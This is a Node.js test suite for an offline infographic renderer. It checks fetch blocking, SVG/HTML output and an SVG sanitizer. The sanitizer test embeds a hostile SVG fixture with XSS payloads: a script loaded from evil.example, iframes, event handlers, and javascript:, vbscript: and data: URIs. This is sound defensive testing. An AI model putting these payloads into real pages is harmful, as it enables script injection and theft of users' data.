import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { after, before, test } from "node:test";
import { createTempWorkspace, runCli } from "./helpers.mjs";

const EXAMPLE_SLUGS = ["funnel", "architecture", "compare", "roadmap", "pyramid", "orgchart"];

let ws;

before(() => {
  ws = createTempWorkspace("shipgraphic-ssr-");
});

after(() => {
  ws?.cleanup();
});

test("offline fetch guard intercepts external requests before vendor load and makes 0 underlying network calls", async () => {
  let canaryCalls = 0;
  const origFetch = globalThis.fetch;
  globalThis.fetch = async () => {
    canaryCalls += 1;
    throw new Error("Underlying fetch must never be called");
  };

  try {
    const renderMod = await import("../src/render.mjs");
    renderMod.resetBlockedFetchUrls();

    await assert.rejects(
      () => globalThis.fetch("https://weavefox.cn/api/icon?text=secret"),
      /offline/i
    );
    assert.equal(canaryCalls, 0, "Underlying fetch canary must have 0 invocations");
    assert.equal(renderMod.getBlockedFetchUrls().length, 1);

    // Render all 6 EN examples programmatically and verify 0 fetch attempts occur
    renderMod.resetBlockedFetchUrls();
    const outEn = path.join(ws.root, "prog-en");
    const res = await renderMod.renderSpecs({
      example: "all",
      lang: "en",
      formats: new Set(["svg", "html"]),
      outDir: outEn,
      title: "Programmatic EN Gallery"
    });
    assert.equal(res.items.length, 6);
    assert.equal(canaryCalls, 0, "Expected 0 underlying fetch calls during SSR");
    assert.equal(
      renderMod.getBlockedFetchUrls().length,
      0,
      `Built-in examples must trigger 0 fetch attempts, got: ${renderMod.getBlockedFetchUrls().join(", ")}`
    );

    // Even when a DSL explicitly requests an external icon search, fetch is blocked offline without leaking
    const hostileDsl = [
      "infographic list-grid-badge-card",
      "data",
      "  title Security Isolation Check",
      "  items",
      "    - label oncall=primary",
      "      desc online=24/7",
      "      icon https://weavefox.cn/icon.svg"
    ].join("\n");
    const single = await renderMod.renderSingleSpecToSvg({ id: "hostile-icon", dsl: hostileDsl });
    assert.match(single.svg, /<svg\b/);
    assert.match(single.svg, /oncall=primary/);
    assert.match(single.svg, /online=24\/7/);
    assert.equal(canaryCalls, 0, "Underlying network fetch must still be 0");
    assert.ok(renderMod.getBlockedFetchUrls().length >= 1, "Remote icon fetch must be intercepted and blocked");
  } finally {
    globalThis.fetch = origFetch;
  }
});

test("CLI renders all 6 EN and 6 RU examples offline to SVG and strict-CSP HTML without a browser", () => {
  for (const lang of ["en", "ru"]) {
    const outDir = path.join(ws.root, `cli-${lang}`);
    const res = runCli(
      ws,
      ["render", "--example", "all", "--lang", lang, "--format", "svg,html", "--out", outDir],
      {
        extraEnv: {
          CHROME_PATH: "/nonexistent-chrome-bin",
          PLAYWRIGHT_BROWSERS_PATH: "/nonexistent-pw"
        }
      }
    );
    assert.equal(res.status, 0, `CLI render (${lang}) failed:\n${res.stdout}\n${res.stderr}`);

    for (const slug of EXAMPLE_SLUGS) {
      const svgPath = path.join(outDir, `${slug}.svg`);
      assert.ok(fs.existsSync(svgPath), `Missing ${slug}.svg for lang=${lang}`);
      const svg = fs.readFileSync(svgPath, "utf8");
      assert.match(svg, /<svg\b/);
      assert.match(svg, /viewBox="[^"]+"/);
      assert.match(svg, /<foreignObject\b/);
      assert.equal(svg.includes("<?xml-stylesheet"), false, `${slug}.svg must strip external xml-stylesheet`);
      assert.doesNotMatch(svg, /https?:\/\/assets\.antv/i);
      if (lang === "ru") {
        assert.match(svg, /[\u0400-\u04FF]/, `Expected Cyrillic labels inside RU ${slug}.svg`);
      } else {
        assert.doesNotMatch(svg, /[\u0400-\u04FF]/, `Expected 0 Cyrillic inside EN ${slug}.svg`);
      }
    }

    const htmlPath = path.join(outDir, "index.html");
    assert.ok(fs.existsSync(htmlPath), `Missing index.html for lang=${lang}`);
    const html = fs.readFileSync(htmlPath, "utf8");
    assert.match(html, /^<!doctype html>/i);
    assert.ok(html.includes(`<html lang="${lang}">`), `Expected <html lang="${lang}">`);
    assert.ok(html.includes('<meta charset="utf-8">'), "Expected <meta charset=\"utf-8\">");
    assert.ok(
      html.includes(
        '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'; style-src \'unsafe-inline\'; img-src data:; font-src data:;">'
      ),
      "Expected exact strict Content-Security-Policy meta tag"
    );
    assert.match(html, /data:font\/woff2;base64,[A-Za-z0-9+/=]{100,}/, "Expected embedded offline Montserrat woff2");
    assert.equal(html.includes("<?xml-stylesheet"), false);
    const inlineSvgCount = (html.match(/<svg\b/g) || []).length;
    assert.equal(inlineSvgCount, 6, `Expected 6 inline SVGs in index.html (${lang}), got ${inlineSvgCount}`);
  }
});

test("attribute-exact SVG sanitizer preserves 'oncall=primary' and 'online=24/7' while stripping dangerous tags, event attrs, and URI schemes", async () => {
  const { sanitizeSvg } = await import("../src/render.mjs");

  const dirtySvg = [
    '<?xml version="1.0" encoding="UTF-8"?>',
    '<?xml-stylesheet href="https://assets.antv.antgroup.com/font.css" type="text/css"?>',
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 200" onload = "alert(1)" ONERROR=\'1>0 && evil()\' onmouseover=boom() data-tag="oncall=primary">',
    '  <script type="text/javascript">window.pwn = true;</script>',
    '  <script src="https://evil.example/payload.js" />',
    '  <iframe src="https://evil.example/frame"></iframe>',
    '  <object data="https://evil.example/obj"><object data="nested">inner</object><b>nestedObjectLeak</b><script>window.nestedPwn=1;</script></object>',
    '  <embed src="https://evil.example/embed.swf" />',
    '  <g onclick=\'evil()\' transform="translate(10, 20)">',
    '    <a ping="https://evil.example/ping" href="javascript:alert(1)" xlink:href=" &#10; data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">',
    '      <text x="10" y="20">oncall=primary | online=24/7 | onclick=literal_text</text>',
    "    </a>",
    '    <a href="&#x6a;avascript:evil()" xlink:href="vbscript:msgbox(1)"><rect width="10" height="10"/></a>',
    '    <a href="data:image/svg+xml,&lt;svg onload=alert(1)&gt;"><rect width="5" height="5"/></a>',
    '    <use href="#safe-symbol" xlink:href="#safe-symbol"/>',
    "    <foreignObject x=\"0\" y=\"30\" width=\"300\" height=\"80\">",
    '      <div xmlns="http://www.w3.org/1999/xhtml" onfocusin = "steal()"><span>oncall=primary and online=24/7</span></div>',
    "    </foreignObject>",
    "  </g>",
    "</svg>"
  ].join("\n");

  const clean = sanitizeSvg(dirtySvg);

  // Preserved user text and safe attributes
  assert.ok(clean.includes("oncall=primary | online=24/7 | onclick=literal_text"));
  assert.ok(clean.includes("<span>oncall=primary and online=24/7</span>"));
  assert.ok(clean.includes('data-tag="oncall=primary"'));
  assert.ok(clean.includes('href="#safe-symbol"'));
  assert.ok(clean.includes('viewBox="0 0 400 200"'));

  // Stripped dangerous payloads
  assert.equal(clean.includes("<?xml-stylesheet"), false);
  assert.doesNotMatch(clean, /<script\b/i);
  assert.doesNotMatch(clean, /window\.pwn/i);
  assert.doesNotMatch(clean, /nestedPwn/i);
  assert.doesNotMatch(clean, /nestedObjectLeak/i);
  assert.doesNotMatch(clean, /<iframe\b/i);
  assert.doesNotMatch(clean, /<object\b/i);
  assert.doesNotMatch(clean, /<embed\b/i);
  assert.doesNotMatch(clean, /\bping\s*=/i);
  assert.doesNotMatch(clean, /data:image\/svg\+xml/i);
  assert.doesNotMatch(clean, /\bonload\s*=/i);
  assert.doesNotMatch(clean, /\bonerror\s*=/i);
  assert.doesNotMatch(clean, /\bonmouseover\s*=/i);
  assert.doesNotMatch(clean, /\bonclick\s*=\s*['"]evil/i);
  assert.doesNotMatch(clean, /\bonfocusin\s*=/i);
  assert.doesNotMatch(clean, /javascript:/i);
  assert.doesNotMatch(clean, /&#x6a;avascript/i);
  assert.doesNotMatch(clean, /vbscript:/i);
  assert.doesNotMatch(clean, /data:text\/html/i);

  // E2E CLI render with oncall=primary and online=24/7 in DSL
  const dslFile = path.join(ws.root, "oncall.dsl");
  const outDir = path.join(ws.root, "oncall-out");
  fs.writeFileSync(
    dslFile,
    [
      "infographic sequence-steps-simple",
      "data",
      "  title Incident Response Rotation",
      "  items",
      "    - label oncall=primary",
      "      desc online=24/7",
      "    - label oncall=secondary",
      "      desc handoff=15m"
    ].join("\n"),
    "utf8"
  );
  const res = runCli(ws, ["render", dslFile, "--format", "svg,html", "--out", outDir]);
  assert.equal(res.status, 0, res.stderr);
  const renderedSvg = fs.readFileSync(path.join(outDir, "oncall.svg"), "utf8");
  assert.ok(renderedSvg.includes("oncall=primary"));
  assert.ok(renderedSvg.includes("online=24/7"));
});

test("examples and templates subcommands export built-in examples and list available templates", () => {
  const copyDir = path.join(ws.root, "copied-examples");
  const exRes = runCli(ws, ["examples", "--lang", "ru", copyDir]);
  assert.equal(exRes.status, 0, exRes.stderr);
  for (const slug of EXAMPLE_SLUGS) {
    assert.ok(fs.existsSync(path.join(copyDir, `${slug}.dsl`)), `Missing copied ${slug}.dsl`);
  }

  const allTpl = runCli(ws, ["templates"]);
  assert.equal(allTpl.status, 0, allTpl.stderr);
  const lines = allTpl.stdout.trim().split("\n").filter(Boolean);
  assert.ok(lines.length >= 100, `Expected >= 100 templates, got ${lines.length}`);

  const seqTpl = runCli(ws, ["templates", "--family", "sequence-"]);
  assert.equal(seqTpl.status, 0, seqTpl.stderr);
  const seqLines = seqTpl.stdout.trim().split("\n").filter(Boolean);
  assert.ok(seqLines.length >= 15);
  assert.ok(seqLines.every((t) => t.startsWith("sequence-")));
});
